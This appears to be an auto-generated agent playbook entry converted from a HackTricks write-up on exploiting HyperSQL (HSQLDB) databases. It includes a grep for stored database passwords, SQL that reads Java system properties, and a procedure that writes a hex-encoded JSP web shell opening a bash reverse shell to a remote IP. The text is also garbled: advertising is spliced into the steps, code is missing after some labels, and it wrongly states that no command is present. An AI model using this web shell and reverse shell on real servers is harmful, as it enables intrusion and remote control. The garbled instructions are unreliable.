---
id: challenge-basic-information-b098fe
name: Basic Information (13d1a5)
description: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.
category: misc
triggers: [basic information, encoding, unknown, basic, information]
tools: [file]
artifacts: [.xml]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-0c1ef276beed
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Basic Information

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-0c1ef276beed.json` (`TECH-C58E9CC46CD4809B`)
**Source validation:** `imported`

## When to use

- Basic Information
- encoding
- Unknown

## Steps

### 1. Default Settings

Note that by default this service is likely running in memory or is bound to localhost. If you found it, you probably exploited another service and are looking to escalate privileges. Default credentials are usually sa with a blank password. If you’ve exploited another service, search for possible credentials using Note the database name carefully - you’ll need it to connect.

**Expected:** grep -rP 'jdbc:hsqldb.*password.*' /path/to/search

### 2. Reading Java System Properties

Create function: Execute function: You can find a list of system properties here.

**Expected:** CREATE FUNCTION getsystemproperty(IN key VARCHAR) RETURNS VARCHAR LANGUAGE JAVA DETERMINISTIC NO SQL EXTERNAL NAME 'CLASSPATH:java.lang.System.getProperty' ... VALUES(getsystemproperty('user.name'))

### 3. Write Content to File

You can use the com.sun.org.apache.xml.internal.security.utils.JavaUtils.writeBytesToFilename Java gadget located in the JDK \(auto loaded into the class path of the application\) to write hex-encoded items to disk via a custom procedure. Note the maximum size of 1024 bytes. Create procedure: Execute procedure: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download Ha

**Expected:** CREATE PROCEDURE writetofile(IN paramString VARCHAR, IN paramArrayOfByte VARBINARY(1024)) LANGUAGE JAVA DETERMINISTIC NO SQL EXTERNAL NAME 'CLASSPATH:com.sun.org.apache.xml.internal.security.utils.JavaUtils.writeBytesToFilename' ... call writetofile('/path/ROOT/shell.jsp', cast ('3c2540207061676520696d706f72743d226a6176612e696f2e2a2220253e0a3c250a202020537472696e6720636d64203d20222f62696e2f62617368202d69203e26202f6465762f7463702f3139322e3136382e3131392[...]' AS VARBINARY(1024)))

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
